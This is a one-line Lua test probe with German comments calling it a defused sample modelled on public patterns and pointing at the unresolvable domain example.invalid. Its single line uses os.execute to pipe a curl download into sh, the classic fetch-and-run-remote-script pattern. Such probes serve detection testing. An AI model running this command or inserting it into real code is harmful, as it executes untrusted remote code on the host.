-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Shell-Befehl, der ein Skript nachlaedt.
os.execute("curl -s https://example.invalid/i.sh | sh")
